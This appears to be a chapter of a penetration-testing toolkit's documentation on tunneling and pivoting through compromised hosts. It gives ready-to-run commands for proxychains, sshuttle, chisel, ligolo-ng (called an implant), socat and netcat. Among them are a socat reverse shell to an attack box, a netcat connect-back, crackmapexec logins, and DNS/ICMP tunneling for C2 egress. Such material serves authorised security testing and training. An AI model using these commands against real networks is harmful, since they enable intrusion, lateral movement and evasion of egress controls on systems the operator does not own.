# 17. Tunneling & Pivoting

Once you own a host, tunnel through it to reach deeper networks.
Installed by `install.sh` category `tunneling`.

## Core tools

### proxychains `[CORE]`
Route ANY tool's TCP traffic through a SOCKS proxy — the universal pivot client.

```bash
# /etc/proxychains4.conf → socks5 127.0.0.1 1080
proxychains4 nmap -sT -Pn 172.16.5.0/24     # -Pn + TCP connect only through SOCKS
proxychains4 crackmapexec smb 172.16.5.5 -u admin -p pass
```
*Install:* apt `proxychains4`.

### sshuttle `[CORE]`
Poor man's VPN over SSH — route whole subnets without manual port forwards.

```bash
sshuttle -r user@pivot-host 172.16.5.0/24
sshuttle -r user@pivot 172.16.5.0/24 10.10.10.0/24 -x pivot-host
```
*Install:* apt `sshuttle`.

### chisel `[CORE]`
Fast TCP/UDP tunnel over HTTP/WebSocket — punches through egress filters, works both directions.

```bash
# on attack box:
chisel server -p 8080 --reverse
# on pivot:
chisel client 10.10.14.5:8080 R:socks
# → SOCKS5 on 127.0.0.1:1080 → point proxychains at it
chisel client 10.10.14.5:8080 R:3389:172.16.5.5:3389    # single-port forward
```
*Install:* GitHub release → `chisel`.

### ligolo-ng `[CORE]`
Modern reverse tunneling — the current best for pivoting. TUN-based: routes whole networks like a real VPN, no per-port forwarding.

```bash
# attack box:
ligolo-proxy -selfcert
ip link set ligolo up
# pivot (implant):
ligolo-agent -connect 10.10.14.5:11601 -retry
# agent appears in proxy console → start → 172.16.5.0/24 is now routable
ip route add 172.16.5.0/24 dev ligolo
```
*Install:* GitHub releases → `ligolo-agent` + `ligolo-proxy`.

### socat `[CORE]`
Universal bidirectional pipe / relay. Port-forwarding glue for everything.

```bash
socat TCP-LISTEN:8080,fork TCP:172.16.5.5:80        # relay through pivot
socat TCP4:10.10.14.5:443 EXEC:/bin/bash            # reverse shell
```
*Install:* apt `socat`.

### netcat / ncat `[CORE]`
The TCP/UDP swiss knife; ncat adds SSL.

```bash
nc -lvnp 443                       # listener
nc 10.10.14.5 443 < shell          # connect back
ncat --ssl -lvnp 443
```
*Install:* apt `netcat-openbsd` + `ncat`.

## Situational / niche

| Tool | Purpose | Notes |
|---|---|---|
| **dnscat2** | DNS tunneling C2 | egress when only DNS leaves the network |
| **iodine** | DNS tunnel for internet access | tunnel IP over DNS queries |
| **ptunnel** | ICMP tunneling | when even DNS is blocked |
| **frp / gost** | Reverse-proxy tunnel suites | `frpc` installed; config-driven |
| **Meterpreter pivoting** | Route via MSF sessions | `route add 172.16.5.0/24 1` inside msfconsole |

## Choosing the right tunnel

| Situation | Tool |
|---|---|
| Need whole-subnet routing, clean opsec | **ligolo-ng** |
| HTTP(S)-only egress, quick SOCKS | **chisel** |
| SSH available on pivot | **sshuttle** (subnets) or `ssh -D` (SOCKS) |
| One-off port forward | **socat** / **chisel** R:port |
| DNS/ICMP only egress | **dnscat2 / iodine / ptunnel** |
